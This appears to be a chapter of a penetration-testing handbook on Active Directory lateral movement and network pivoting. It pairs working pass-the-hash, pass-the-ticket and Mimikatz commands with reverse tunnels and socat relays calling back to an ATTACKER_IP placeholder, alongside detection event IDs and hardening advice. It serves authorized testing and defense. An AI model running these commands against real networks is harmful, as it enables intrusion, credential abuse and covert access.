---
title: "Lateral Movement, Pivoting, Tunneling & Port Forwarding"
description: "Complete network traversal and lateral movement playbook: PtH, PtT, Pass-the-Certificate (PKINIT), SSH forwarding, Ligolo-ng, Chisel, Sshuttle, Socat, netsh portproxy, double pivoting, covert DNS/ICMP tunnels, detection, and hardening."
chapter: 8
phase: "Lateral Movement"
difficulty: "intermediate"
order: 8
tags: ["pivoting", "tunneling", "ligolo-ng", "chisel", "ssh", "pth", "ptt", "lateral-movement"]
relatedLinks:
  - label: "DevHub — HTB Walkthrough"
    href: "/labs/devhub/"
  - label: "Active Directory Under the Hood"
    href: "/blog/active-directory-domain-authentication/"
---

## Mental Model

Enterprise networks segment **DMZs, workstations, internal server VLANs, and Tier 0 management networks**. **Lateral movement** answers *how you authenticate* to the next host; **pivoting** answers *how you route packets* through dual-homed compromised hosts to reach subnets that your operator host cannot reach directly.

```text
Operator Box ──[ Tunnel / SOCKS / TUN ]──> Pivot Host (Dual-Homed) ──> Internal Subnet (172.16.x.0/24)
```

---

## 1. Lateral Movement Without Plaintext Passwords

### Pass-the-Hash (PtH — NTLM)

NTLM never sends the plaintext password across the wire; challenge-response proves knowledge of the **NT hash**. Having the NT hash grants full NTLM authentication wherever signing/restrictions allow.

```bash
# Command execution via SMB / WMI / WinRM / Task Scheduler
nxc smb <TARGET_IP> -u Administrator -H <NT_HASH> -x "whoami"
impacket-psexec -hashes :<NT_HASH> <DOMAIN>/Administrator@<TARGET_IP>   # Drops service binary (loud!)
impacket-smbexec -hashes :<NT_HASH> <DOMAIN>/Administrator@<TARGET_IP>  # Semi-interactive, no binary drop
impacket-wmiexec -hashes :<NT_HASH> <DOMAIN>/Administrator@<TARGET_IP>  # Uses WMI (quieter than psexec)
impacket-atexec -hashes :<NT_HASH> <DOMAIN>/Administrator@<TARGET_IP> "whoami"  # Scheduled Task (one-shot)
evil-winrm -i <TARGET_IP> -u Administrator -H <NT_HASH>

# RDP via Restricted Admin Mode (requires DisableRestrictedAdmin = 0 on target)
xfreerdp3 /v:<TARGET_IP> /u:Administrator /pth:<NT_HASH> /d:<DOMAIN>
```

### Pass-the-Ticket (PtT — Kerberos)

Inject a stolen `.kirbi` (Windows/Rubeus) or `.ccache` (Linux/Impacket) Kerberos ticket directly into the session. **Always use FQDNs matching the SPN—never raw IPs.**

```bash
# Linux: convert .kirbi <-> .ccache and authenticate with Kerberos (-k -no-pass)
impacket-ticketConverter ticket.kirbi ticket.ccache
export KRB5CCNAME=$(pwd)/ticket.ccache
impacket-wmiexec -k -no-pass <DOMAIN>/<USER>@<TARGET_FQDN>
evil-winrm -i <TARGET_FQDN> -r <DOMAIN>
```

```cmd
# Windows: inject ticket into current logon session
Rubeus.exe ptt /ticket:ticket.kirbi
klist
dir \\<DC_FQDN>\C$
```

### Pass-the-Certificate (PKINIT / UnPAC-the-Hash)

When a `.pfx` certificate is obtained (AD CS ESC1–ESC8 or machine cert store), request a TGT via **PKINIT** and recover the NT hash automatically:

```bash
certipy-ad auth -pfx user.pfx -dc-ip <DC_IP>
```

---

## 2. Pivoting Tool Comparison

| Tool | Transport | Speed & UX | Best Scenario |
|---|---|---|---|
| **`ligolo-ng`** | Virtual TUN + TLS | **Fastest, no `proxychains` needed** | Default modern choice for multi-subnet labs & engagements |
| **SSH (`-L`/`-R`/`-D`)** | SSH | Very fast, native | When SSH access exists on Linux/Windows pivot |
| **`chisel`** | HTTP/WebSocket | Fast, firewall-friendly | When only HTTP/HTTPS egress is permitted |
| **`sshuttle`** | SSH + transparent proxy | Easy, auto-routes subnets | Linux-to-Linux transparent subnet routing |
| **`socat`** | Raw TCP/UDP relay | Minimal | Quick single-port or reverse-shell relay |
| **`netsh` / `plink.exe`** | Built-in Windows / SSH | Zero drop (`netsh`) | Windows pivot without uploading third-party tools |

---

## 3. SSH Port Forwarding & Dynamic SOCKS5

```bash
# Local Forward (-L): map internal 127.0.0.1:8888 to your local 127.0.0.1:8888
ssh -L 8888:127.0.0.1:8888 user@<PIVOT_IP>

# Remote / Reverse Forward (-R): expose a port from target network back to your box
ssh -R 9000:127.0.0.1:8000 user@<ATTACKER_IP>

# Dynamic SOCKS5 Proxy (-D): route any TCP tool through proxychains4
ssh -D 1080 -N -f user@<PIVOT_IP>
# Ensure /etc/proxychains4.conf ends with: socks5 127.0.0.1 1080
proxychains4 nmap -sT -Pn -p 445,3389,5985 <INTERNAL_IP>
```

> **Note:** Always pass **`-sT`** (TCP Connect) and **`-Pn`** (skip ping) through SOCKS5—raw SYN packets (`-sS`) and ICMP pings cannot traverse SOCKS proxies.

---

## 4. Ligolo-ng (Native TUN Routing — Recommended)

Unlike SOCKS proxies, **Ligolo-ng** creates a virtual kernel TUN interface (`ligolo`), allowing `nmap`, `nxc`, `bloodhound`, and `evil-winrm` to run **natively** against internal CIDRs with zero `proxychains` overhead.

```bash
# Attacker (Ligolo-ng >= 0.6): create TUN interface in-console & start TLS proxy server
./proxy -selfcert
# Optionally auto-create interface:
# ligolo-ng » interface_create --name "evil-cha"
# Or manually on Linux:
sudo ip tuntap add user "$USER" mode tun ligolo
sudo ip link set ligolo up

# Pivot target (Linux/Windows): connect agent back to attacker (no admin required on agent)
./agent -connect <ATTACKER_IP>:11601 -ignore-cert
# For TLS fingerprint pinning instead of -ignore-cert:
# ./agent -connect <ATTACKER_IP>:11601 -accept-fingerprint <FINGERPRINT>

# Inside Ligolo proxy console:
ligolo-ng » session          # Select connected agent
ligolo-ng » ifconfig         # Inspect pivot's internal interfaces & subnets
[Agent : user@host] » tunnel_start --tun evil-cha   # Start tunnel on chosen interface

# Add route either manually or via Ligolo >= 0.6 helper command:
ligolo-ng » interface_add_route --name evil-cha --route 192.168.2.0/24
# Manual Linux equivalent:
sudo ip route add 192.168.2.0/24 dev evil-cha

# Reverse listener inside Ligolo (catch reverse shells from internal subnet!)
[Agent : user@host] » listener_add --addr 0.0.0.0:4444 --to 127.0.0.1:4444 --tcp
# View/stop listeners:
[Agent : user@host] » listener_list
[Agent : user@host] » listener_stop 0
```

---

## 5. Chisel, Double Pivoting, `netsh`, `socat` & Covert Tunnels

### Chisel (Reverse SOCKS5 over HTTP/WebSocket)

```bash
# Attacker: start reverse server
./chisel server --reverse -p 8000

# Pivot target: connect back & expose SOCKS5 on attacker 127.0.0.1:1080
./chisel client <ATTACKER_IP>:8000 R:socks

# Single-port reverse forward over Chisel
./chisel client <ATTACKER_IP>:8000 R:9090:172.16.5.10:8080
```

### Double Pivoting (`Attacker -> Pivot A -> Pivot B -> Internal`)

```text
Attacker ──> Pivot A (10.10.x.x) ──> Pivot B (172.16.1.x) ──> Target (172.16.2.x)
```

In Ligolo-ng, add a listener on Pivot A (`listener_add --addr 0.0.0.0:11601 --to 127.0.0.1:11601 --tcp`), point Pivot B's agent at `Pivot_A_IP:11601`, switch sessions, and add `sudo ip route add 172.16.2.0/24 dev ligolo`.

### Windows Built-In `netsh` Port Forwarding & `socat` Relay

```cmd
# Requires Admin on Windows pivot
netsh interface portproxy add v4tov4 listenport=8080 listenaddress=0.0.0.0 connectport=80 connectaddress=172.16.5.10
netsh interface portproxy show all
# Cleanup:
netsh interface portproxy delete v4tov4 listenport=8080 listenaddress=0.0.0.0
```

```bash
# Lightweight TCP relay with socat
socat TCP4-LISTEN:8443,fork TCP4:<ATTACKER_IP>:4444
```

### Restrictive Egress: DNS & ICMP Tunneling

When all TCP egress is blocked, DNS (`dnscat2` / `iodine` over UDP `53`) or ICMP (`ptunnel-ng`) provide low-bandwidth fallback channels—at the cost of elevated DNS query-length/entropy anomalies.

---

## 6. Mechanics, Limits & Defensive Telemetry

### Authentication Material and Lateral Controls
- **Pass-the-Hash:** A captured NT hash can satisfy NTLMv2 authentication because the client computes the response from the hash. It does not work for Kerberos-only accounts/services or where NTLM is blocked, and it does not reveal the plaintext password. Target authorization still depends on the hash's account privileges. SMB/LDAP signing stops relay but not direct pass-the-hash authentication; **Protected Users** restricts NTLM and other weak delegation/credential exposure for its members, and disabling NTLM reduces the surface. `psexec` creates a service and drops a binary (loud); `wmiexec` uses WMI and leaves WMI/process artifacts; `atexec` creates a scheduled task; `evil-winrm` uses WinRM and PowerShell logging. The "quieter" label is relative, not invisible.
- **Pass-the-Ticket:** A TGT can request service tickets for many services until it expires/is revoked; a service ticket only authenticates to the specific service/SPN it was issued for (subject to service behavior and delegation). Tickets are cached per logon session; injecting into the wrong session or using an IP instead of the SPN hostname causes Kerberos to fail or fall back to NTLM. Ticket encryption type, PAC signatures, and `krbtgt` rotation affect validity; forged tickets (Golden/Silver) require the relevant keys. Credential Guard protects TGT keys in VTL1; it does not make stolen tickets useless if they are already in an attacker's hands.
- **PKINIT/UnPAC-the-Hash:** AD CS-issued certificates authenticate via PKINIT and, depending on the KDC configuration and certificate/account settings, can yield a TGT and NT hash (`UnPAC-the-Hash` obtains the hash from the PAC credential info when the account has RC4 keys/`msDS-SupportedEncryptionTypes` permits). The certificate must be valid for authentication (EKU, SAN, template permissions, CA trust) and the account must be enabled. Certificate theft (PFX, machine cert store, DPAPI-protected keys) is a credential-theft path in its own right, which is why AD CS hardening and certificate protection matter.

### Tunneling and Routing Mechanics
- **SSH forwarding:** `-L local:host:port` listens on the SSH client and forwards through the SSH server; `-R` listens on the SSH server side and forwards to a destination reachable from the client; `-D` exposes a SOCKS proxy. `GatewayPorts` controls whether remote forwards bind to non-loopback interfaces; `AllowTcpForwarding` and `PermitOpen` can restrict them. SOCKS carries TCP (and optionally UDP via SOCKS5), not ICMP; tools that require raw packets fail unless wrapped (e.g., `proxychains`/SOCKS-aware tools) or replaced by a TUN-based tunnel.
- **Ligolo-ng:** The agent creates a connection from the pivot to the proxy; the proxy exposes a TUN interface and routes chosen subnets through the selected session. The attacker must add OS routes (`ip route add ... dev ligolo`) and, for reverse connections from the internal network, configure a listener on the agent side. Routing changes affect the attacker host, so isolate routes per session and remove them during cleanup. The agent runs with the pivot user's privileges; installing a TUN device/agent on Windows may require elevated rights depending on the implementation. The proxy's TLS certificate validation (`-selfcert`/`-ignore-cert`) is a lab convenience, not a production security control.
- **Chisel/HTTP tunnels:** Chisel carries a multiplexed protocol over HTTP/WebSocket; reverse mode requires the server to allow reverse connections, and SOCKS or specific port forwards are configured on the client. It blends with web traffic but creates distinctive long-lived WebSocket/HTTP patterns and TLS/SNI mismatch anomalies. Firewalls with TLS inspection or application proxies may block or log it.
- **`netsh portproxy`:** Uses the Windows IP Helper service and stores `v4tov4`/`v6tov4` entries in the registry (`HKLM\SYSTEM\CurrentControlSet\Services\PortProxy\...`). It is a simple TCP relay, not anonymization; Windows Firewall rules must allow the listening port, and the entry persists until deleted. It does not provide authentication or encryption.
- **Double pivoting:** Each hop expands the routing path and failure points. TUN/session-based tools (Ligolo) can chain agents by listening on a pivot for the next agent; SOCKS chains require proxy chaining or nested forwards. Name resolution and Kerberos SPNs must still match the final target host, not the pivot; DNS resolution through tunnels needs explicit configuration (hosts file, resolver, or DNS-over-TCP) or tools may query the wrong resolver.
- **DNS/ICMP tunnels:** These encode data in DNS queries/responses or ICMP payloads, often with an authoritative domain controlled by the attacker. They are low-bandwidth and high-latency, and require outbound DNS/ICMP egress. Detection includes anomalous query volumes/lengths/entropy, unusual record types (TXT/NULL), repeated subdomains, high-volume ICMP payloads, and DNS queries to atypical/unpopular domains. Encrypted DNS or DNS filtering can constrain them.

### Telemetry & Detection
Lateral movement creates authentication and network telemetry: Windows `4624` logon type 3 (network) and type 10 (RDP), type 9 (NewCredentials/Restricted Admin-ish), `4625` failures, `4648` explicit credentials, `4672` special privileges, `4768`/`4769` Kerberos requests, `5140`/`5145` share access, service creation `7045`/`4697`, scheduled task creation (Task Scheduler operational logs / Sysmon), WMI activity, and PowerShell/WinRM logs. Network flow records show unusual SMB/RDP/WinRM/tunnel connections across segments. Defenders should baseline admin workstations and Tier-0 access, block workstation-to-workstation administrative ports, enforce LAPS and tiered administration, disable NTLM where possible, and alert on new portproxy entries or long-lived outbound WebSocket tunnels. Limits: legitimate admin activity and monitoring agents generate similar events; compromised credentials within their normal scope may look authorized until behavior/timing/asset anomalies are correlated.

---

## 7. Windows Remote Execution Deep Dive

Lateral movement execution methods differ mainly in **authenticated protocol, service created, output channel, firewall requirements, and telemetry**.

| Method | Protocol / Ports | Command Examples | Typical Artifacts |
|---|---|---|---|
| **PsExec** | SMB/RPC 445/135 | `impacket-psexec domain/user:pass@target`, `psexec.exe \\target -s cmd` | Service `PSEXESVC`, binary dropped to `ADMIN$`, Event 7045, 4624 type 3, 5140/5145, named pipe |
| **SMBExec** | SMB/RPC | `impacket-smbexec domain/user:pass@target` | Creates service with `cmd.exe /Q /c ...` redirecting output to temp file; no large binary drop; service events |
| **WMIExec** | WMI/RPC 135 + dynamic RPC, SMB output | `impacket-wmiexec domain/user:pass@target`, `wmic /node:target process call create` | WMI process creation, output file under `ADMIN$` read via SMB, `Win32_Process` events |
| **AtExec** | Task Scheduler / RPC | `impacket-atexec domain/user:pass@target "whoami"` | Scheduled task creation (`4698`), task service events, output file |
| **DCOMExec** | DCOM/RPC | `impacket-dcomexec domain/user:pass@target` (`-object MMC20`/`ShellWindows`/`ShellBrowserWindow`) | DCOM activation, service/process events, dynamic RPC |
| **WinRM / PowerShell Remoting** | 5985 HTTP / 5986 HTTPS | `evil-winrm -i target -u user -H hash`, `nxc winrm ... -X 'whoami'`, `Invoke-Command` | PowerShell 4103/4104, WinRM operational logs, 4624 type 3, process events |
| **Scheduled Task** | SMB/RPC/AT | `schtasks /S target /U ... /P ... /Create ...`, `impacket-atexec` | 4698/4699 task creation/deletion, `schtasks` process, task XML |
| **SCM Service** | SMB/RPC | `sc \\target create ...`, `sc \\target start ...` | 7045 service creation, 4697, service binary/command line |
| **RDP** | 3389 | `xfreerdp3 /v:target /u:user /p:pass /d:domain`, `mstsc` | 4624 type 10, RDP client logs, `TerminalServices` operational logs |
| **WMI/CIM** | 135/RPC | `Invoke-CimMethod -ClassName Win32_Process -MethodName Create ...` | WMI-Activity logs, process creation, dynamic RPC |
| **WinRS** | WinRM | `winrs -r:target -u:domain\user -p:pass "cmd /c whoami"` | WinRM and process telemetry |

### Impacket & NetExec Execution Examples

```bash
# Pass-the-hash / password execution
impacket-psexec -hashes :<NT_HASH> <DOMAIN>/<USER>@<TARGET_IP>
impacket-smbexec -hashes :<NT_HASH> <DOMAIN>/<USER>@<TARGET_IP>
impacket-wmiexec -hashes :<NT_HASH> <DOMAIN>/<USER>@<TARGET_IP> "whoami"
impacket-dcomexec -hashes :<NT_HASH> <DOMAIN>/<USER>@<TARGET_IP>
impacket-atexec -hashes :<NT_HASH> <DOMAIN>/<USER>@<TARGET_IP> "cmd /c whoami > C:\\Temp\\out.txt"

# Kerberos ticket authentication (-k -no-pass with KRB5CCNAME set and FQDN target)
export KRB5CCNAME=/path/ticket.ccache
impacket-wmiexec -k -no-pass <DOMAIN>/<USER>@<TARGET_FQDN>

# NetExec remote command execution
nxc smb <TARGET_IP> -u '<USER>' -p '<PASS>' -x "whoami"
nxc smb <TARGET_IP> -u '<USER>' -H '<NT_HASH>' -X "Get-Process | Select -First 3"
nxc winrm <TARGET_IP> -u '<USER>' -p '<PASS>' -X "whoami /all"
nxc smb <TARGET_IP> -u '<USER>' -p '<PASS>' --exec-method wmiexec -x "hostname"
```

### Native Windows Remote Management

```powershell
# PowerShell Remoting (domain or credential-based)
$cred = Get-Credential
Invoke-Command -ComputerName <TARGET> -Credential $cred -ScriptBlock { whoami; hostname }
Enter-PSSession -ComputerName <TARGET> -Credential $cred
New-PSSession -ComputerName <TARGET> -Credential $cred

# CIM/WMI process creation
$cs = New-CimSession -ComputerName <TARGET> -Credential $cred
Invoke-CimMethod -CimSession $cs -ClassName Win32_Process -MethodName Create -Arguments @{CommandLine='cmd /c whoami > C:\Temp\out.txt'}

# DCOM example (MMC20.Application) — requires DCOM/RPC reachability and admin
$com = [activator]::CreateInstance([type]::GetTypeFromProgID("MMC20.Application", "<TARGET>"))
$com.Document.ActiveView.ExecuteShellCommand("cmd.exe", $null, "/c whoami > C:\Temp\out.txt", "7")
```

```cmd
:: Remote service/task management with explicit credentials
sc \\<TARGET> create SvcName binPath= "cmd /c whoami > C:\Temp\out.txt" start= demand
sc \\<TARGET> start SvcName
sc \\<TARGET> delete SvcName

schtasks /S <TARGET> /U <DOMAIN>\<USER> /P <PASS> /CREATE /TN "TaskName" /TR "cmd /c whoami" /SC ONCE /ST 23:59 /RU SYSTEM /F
schtasks /S <TARGET> /U <DOMAIN>\<USER> /P <PASS> /RUN /TN "TaskName"
schtasks /S <TARGET> /U <DOMAIN>\<USER> /P <PASS> /DELETE /TN "TaskName" /F

:: SMB admin shares
net use \\<TARGET>\C$ /user:<DOMAIN>\<USER> <PASS>
dir \\<TARGET>\C$
copy tool.exe \\<TARGET>\C$\Windows\Temp\tool.exe
```

### RDP & Restricted Admin

```bash
# Basic RDP from Linux (use a clean profile/directory per engagement)
xfreerdp3 /v:<TARGET_IP> /u:<USER> /p:<PASS> /d:<DOMAIN> /dynamic-resolution /cert:ignore +clipboard
# Pass-the-hash requires Restricted Admin mode on target (DisableRestrictedAdmin=0):
xfreerdp3 /v:<TARGET_IP> /u:Administrator /pth:<NT_HASH> /d:<DOMAIN> /cert:ignore
```

Restricted Admin (`/restricted-admin`) prevents forwarding credentials to the target, reducing credential exposure, but is disabled by default on modern Windows and should be controlled. Remote Credential Guard protects credentials during RDP from supported clients; do not confuse it with Restricted Admin. Always terminate sessions and disconnect cleanly; RDP artifacts include user profiles, recent documents, clipboard/Drive redirection, and logon events.

---

## 8. Credential & Ticket Movement in Practice

### Overpass-the-Hash / Pass-the-Key

With an NTLM hash or AES key, request a Kerberos TGT as if using a password/key, then use Kerberos service tickets. This is useful when NTLM is disabled or SMB signing makes NTLM less useful, and avoids sending NTLM while still requiring valid Kerberos credentials.

```bash
# Linux: get TGT with NT hash (RC4) or AES key
impacket-getTGT -hashes :<NT_HASH> <DOMAIN>/<USER>
impacket-getTGT -aesKey <AES256_KEY> <DOMAIN>/<USER>
export KRB5CCNAME=$(pwd)/<USER>.ccache
klist
impacket-wmiexec -k -no-pass <DOMAIN>/<USER>@<TARGET_FQDN>
```

```cmd
:: Windows (authorized lab): Rubeus
Rubeus.exe asktgt /user:<USER> /domain:<DOMAIN> /rc4:<NT_HASH> /ptt
Rubeus.exe asktgt /user:<USER> /domain:<DOMAIN> /aes256:<AES_KEY> /ptt
:: Mimikatz alternative
mimikatz.exe "sekurlsa::pth /user:<USER> /domain:<DOMAIN> /ntlm:<NT_HASH> /run:cmd.exe" exit
```

**Ticket cache/session caveats:** Kerberos uses SPNs based on the target hostname/FQDN. Using an IP triggers NTLM fallback or failure; ensure DNS resolves to the target and system time is within Kerberos skew (usually 5 minutes). `KRB5CCNAME` must point to the `.ccache`; Windows tickets are injected into a logon session (`/ptt`). Ticket encryption (`rc4_hmac` vs `aes256_cts_hmac_sha1`) and `msDS-SupportedEncryptionTypes` affect whether a requested ticket type succeeds.

### Token Impersonation & Explicit Credentials

- On Windows post-exploitation, `whoami /priv`, `getuid`, `impersonate`, `steal_token`, `rev2self`, `make_token` (Meterpreter/C2) or `Invoke-TokenManipulation` (PowerView? in some builds) allow using another logged-on user's token. Requires appropriate privileges (`SeDebugPrivilege`/admin) and a token available in an accessible session. Token theft often leaves no password but fails for network authentication unless delegation/credential material is available.
- `runas /netonly /user:DOMAIN\user cmd` creates a network-only logon in the new process for remote SMB/WMI/RPC access; interactive logon requires the password.
- `cmdkey /add:target /user:... /pass:...` stores credentials for `runas /savecred`; check `cmdkey /list`.
- **PtT via Rubeus/Mimikatz** and **Pass-the-Certificate** (PKINIT) are covered in Chapter 07/10; certificates can be converted to TGT and NT hash (`certipy auth`).

### Credential Material for Lateral Movement

| Material | Can Authenticate Directly? | Notes |
|---|---|---|
| Plaintext password | Yes (NTLM/Kerberos) | Strongest; respect MFA/policy and lockout |
| NT hash | Yes, NTLM only (unless overpass-the-hash to TGT) | Blocked by NTLM policy/Protected Users in many cases; SMB signing stops relay but not PtH |
| AES128/256 key | Yes, Kerberos (`asktgt`/`aesKey`) | Needed for AES-only accounts/`msDS-SupportedEncryptionTypes` |
| Kerberos TGT (.kirbi/.ccache) | Yes, request service tickets | Valid until expiry/renewal; injection into session/cache |
| Kerberos TGS | Only to its target SPN/service | Not generic admin; may be used for service abuse / delegation |
| AD CS certificate (.pfx) | Yes, PKINIT → TGT + NT hash (depending on config) | Certificate must have client-auth EKU/valid SAN and CA trust |
| Net-NTLMv2 hash | No (unless relayed/cracked) | Offline cracking only, or SMB/LDAP/etc. relay |
| DCC2 cache | No direct network auth | Cached domain logon only; crack offline |

---

## 9. Tunneling & Forwarding Deep Dive

### SSH Patterns

```bash
# Local forward: local port 8080 -> target-internal host 10.0.0.5:80 via pivot
ssh -N -L 127.0.0.1:8080:10.0.0.5:80 user@pivot
# Remote forward: pivot listens 8080 -> attacker 127.0.0.1:80 (use GatewayPorts cautiously)
ssh -N -R 127.0.0.1:8080:127.0.0.1:80 user@pivot
# Dynamic SOCKS5 from attacker local port
ssh -N -D 127.0.0.1:1080 user@pivot
# Jump through a bastion to an internal host
ssh -J user@jump1,user@jump2 user@internal
# SSH config equivalent
cat >> ~/.ssh/config <<'EOF'
Host pivot
  HostName 10.10.10.20
  User user
  LocalForward 1080 127.0.0.1:1080
  # ProxyJump jump.example
EOF
ssh -N -f pivot
```

### `sshuttle`, `socat`, `proxychains` & `iptables`

```bash
# sshuttle: transparent TCP/DNS proxy over SSH (requires root on Linux client for transparent proxy)
sshuttle -r user@pivot 10.0.0.0/8 --dns
sshuttle --dns -r user@pivot 172.16.5.0/24

# socat: relay local port to internal service through a pivot where you can execute socat
socat TCP-LISTEN:8080,reuseaddr,fork TCP:127.0.0.1:80
# Reverse relay from pivot to attacker: pivot exposes local 9000 to attacker's 9000
socat TCP-LISTEN:9000,reuseaddr,fork TCP:<ATTACKER_IP>:9000
# (Or run socat on pivot to connect to internal service and listen on pivot port; combine with SSH -L)

# proxychains4 config example (~/.proxychains/proxychains.conf)
cat > ~/.proxychains/proxychains.conf <<'EOF'
dynamic_chain
proxy_dns
tcp_read_time_out 15000
tcp_connect_time_out 8000
[ProxyList]
socks5 127.0.0.1 1080
EOF
proxychains4 -f ~/.proxychains/proxychains.conf nmap -sT -Pn -n -p445,3389,5985 <INTERNAL_IP>
proxychains4 curl -s http://<INTERNAL_IP>/
```

SOCKS5 carries TCP; UDP/ICMP generally require a TUN-based tunnel (`ligolo-ng`, VPN, WireGuard) or a SOCKS-aware proxy with UDP support. `proxychains4` works best with dynamically linked TCP clients; DNS may leak unless `proxy_dns` is configured and trusted. For `nmap`, always use `-sT -Pn -n` (Connect scan, no ping) through TCP proxies; SYN scans and OS detection often fail.

```bash
# Enable IP forwarding/NAT on a Linux attacker acting as router (authorized lab)
sudo sysctl -w net.ipv4.ip_forward=1
sudo iptables -t nat -A POSTROUTING -o eth0 -j MASQUERADE
sudo iptables -A FORWARD -i tun0 -o eth0 -j ACCEPT
sudo iptables -A FORWARD -i eth0 -o tun0 -m state --state RELATED,ESTABLISHED -j ACCEPT
```

### Chisel, Ligolo, Gost and Cloud Tunnels

```bash
# Chisel reverse server + client SOCKS and port forward (v1.x syntax)
./chisel server --reverse --port 8000 --tls-cert /path/cert.pem --tls-key /path/key.pem
./chisel client --tls-skip-verify https://<ATTACKER_IP>:8000 R:socks
./chisel client https://<ATTACKER_IP>:8000 R:1080:socks
./chisel client https://<ATTACKER_IP>:8000 R:8080:10.10.10.5:80
# (Default R:socks binds 127.0.0.1:1080 SOCKS5 on the server side; test exact version syntax.)

# Ligolo-ng modern workflow (v0.6+): see section 4; interface_create/interface_add_route/tunnel_start
# Gost (multi-protocol tunnel/proxy) example: local SOCKS5 forwarding through upstream
gost -L socks5://:1080 -F relay://pivot:8080

# DNS/ICMP tunnels (low bandwidth; authorized labs only)
# dnscat2 server: ruby dnscat2-server.rb example.tld
# dnscat2 client: ./dnscat2 example.tld
# iodine (DNS tunnel): iodined -f 10.0.0.1 tunnel.example.tld ; iodine -f tunnel.example.tld
```

**C2 pivot integration:** Cobalt Strike beacons use `socks 1080` / `socks 1080 socks5 enable` (varies by version) and `portfwd add -L 8080 -P 8080 -r 10.0.0.5:80`; Sliver uses `socks5 add` and `portfwd add --remote 10.10.10.10:22`; Metasploit uses `route add <cidr> <session_id>`, `autoroute`, `portfwd add -l 8080 -p 80 -r <internal>`, and `use auxiliary/server/socks_proxy` with `set VERSION 5; set SRVPORT 1080; run -j`. Verify exact syntax for your framework version and refer to Chapter 14.

### Double Pivoting & Routing Traps

- **Preferred:** Ligolo-ng chaining (listener on Pivot A forwards to attacker proxy; deploy a second agent from Pivot B to that listener; add route for B's internal subnet via the new tunnel/interface). Keep one interface/route map per subnet; remove stale routes.
- **SSH chaining:** `ssh -J pivotA pivotB`, nested `-L`/`-R`, or `ProxyCommand nc -X 5 -x 127.0.0.1:1080 %h %p` (via SOCKS). Avoid creating loops where both sides forward the same subnet.
- **Routing:** check `ip route get <target>`, `traceroute`/`tracepath`, and firewall `FORWARD` chains. In containers/VPNs, default routes may conflict with corporate VPN or tunnel software; use specific CIDR routes, not default route replacement.
- **DNS:** if internal DNS is only available inside, configure resolver reachable via tunnel or use `--dns` in sshuttle / `/etc/hosts` for known targets; otherwise Kerberos SPN resolution and virtual host discovery fail.
- **Cleanup:** remove `ip route`, `iptables` rules, TUN interfaces, SSH forwards, portproxy entries, agents/listeners, and any downloaded tools. Document every change.

---

## 10. Lateral Movement OPSEC, Telemetry & Hardening

| Technique | High-Value Telemetry | Noise / OPSEC Notes |
|---|---|---|
| PsExec | 7045 service creation, service binary path, 4624 type 3, 5140/5145 SMB access, named pipe `PSEXESVC`, Event 4688 process creation | Very noisy, binary drop; rename/custom service name helps only superficially and may break EDR signatures |
| WMIExec / WMI | WMI-Activity operational logs (5857/5858/5860/5861), `Win32_Process` creation (4688/Sysmon 1), 4624 type 3, output file under ADMIN$ | Less service noise, still visible via WMI logs and SMB reads |
| AtExec / Scheduled Tasks | 4698/4699/4702, Task Scheduler operational logs, `schtasks.exe`, task XML, 4688 | Task name/path artifacts; executed as configured user |
| WinRM | 4624 type 3, WinRM operational logs (6/91/etc.), PowerShell 4103/4104, script block logging, AMSI | Encrypted HTTP/HTTPS but endpoint logging often detailed |
| DCOM | DCOM/RPC firewall logs, process creation, 4624 type 3, service activation | Dynamic RPC ports can be blocked by firewall/segmentation |
| RDP | 4624 type 10, 4778/4779 session events, TerminalServices logs, client IP | Interactive GUI may trigger user notices; clipboard/file redirection artifacts |
| PtH/PtT | 4624 type 3 with NTLM/Kerberos, 4768/4769, 4672, 4648, unusual account/workstation pairs | Stolen credentials look legitimate; baseline admin behavior and restrict cross-tier logons |
| Tunnels | Long-lived/periodic connections, unusual SNI/TLS fingerprints, high-entropy DNS, WebSocket upgrades, new portproxy routes, TUN/agent process names | Encrypts payload but metadata remains; egress proxy and NetFlow detection help |

**Hardening priorities:** LAPS, Tier-0/1/2 admin separation, PAWs for admin, enforce SMB/LDAP signing, disable NTLM where feasible, Protected Users for Tier-0, host firewalls blocking workstation-to-workstation admin ports, restrict WinRM/RDP to jump hosts, egress allow-listing/DNS inspection, monitor service/task creation and portproxy/TUN changes, and remove local admin rights for helpdesk/operators unless required.

---

## 11. Lateral Movement Lab Exercises

1. In a 2–3 VM lab (attacker, pivot, internal target), establish PtH execution via `wmiexec` and `nxc`; compare WMI and service telemetry.
2. Convert a lab Kerberos TGT/TGS between `.kirbi` and `.ccache`; authenticate with `impacket-wmiexec -k` using FQDN, then demonstrate failure with IP.
3. Configure Ligolo-ng v0.8 with `interface_create`/`tunnel_start`/`interface_add_route`; route to an internal subnet and remove routes/interfaces cleanly.
4. Build an SSH `-D` SOCKS tunnel and an `sshuttle` route; scan internal services with `proxychains4 nmap -sT -Pn`.
5. Set up Chisel reverse SOCKS + port forward; write a cleanup checklist and verify no listener remains.

---

## 12. Detection, Hardening & References

- **Event ID `4624` (`Logon Type 3` / `9`) & `4672`:** Monitor cross-workstation admin logons and abnormal `NtLmSsp` activity.
- **PortProxy Registry Key:** Alert on modifications to `HKLM\SYSTEM\CurrentControlSet\Services\PortProxy\v4tov4`.
- **Hardening:** Deploy **LAPS** (unique local admin passwords), **Protected Users** security group, **Tier 0/1/2** admin separation, and host firewalls blocking workstation-to-workstation SMB/WinRM/RDP; restrict outbound DNS/ICMP where not needed and monitor for anomalous resolution/TXT patterns.

- Ligolo-ng — [Official Documentation](https://docs.ligolo.ng/)
- Microsoft Learn — [Remote Credential Guard (and Restricted Admin mode comparison)](https://learn.microsoft.com/en-us/windows/security/identity-protection/remote-credential-guard)
- Microsoft Learn — [Protected Users Security Group](https://learn.microsoft.com/en-us/windows-server/security/credentials-protection-and-management/protected-users-security-group)
- MITRE ATT&CK — [T1550: Use Alternate Authentication Material](https://attack.mitre.org/techniques/T1550/) & [T1572: Protocol Tunneling](https://attack.mitre.org/techniques/T1572/)
- Impacket — [Official Repository](https://github.com/fortra/impacket)
- NetExec — [NetExec Wiki](https://www.netexec.wiki/)
- `evil-winrm` — [Official Repository](https://github.com/Hackplayers/evil-winrm)
- Chisel — [jpillora/chisel](https://github.com/jpillora/chisel)
- `sshuttle` — [sshuttle/sshuttle](https://github.com/sshuttle/sshuttle)
- Proxychains-ng — [rofl0r/proxychains-ng](https://github.com/rofl0r/proxychains-ng)
- Sliver — [Official Documentation](https://sliver.sh/docs)
- Microsoft Learn — [PsExec (Sysinternals)](https://learn.microsoft.com/en-us/sysinternals/downloads/psexec)
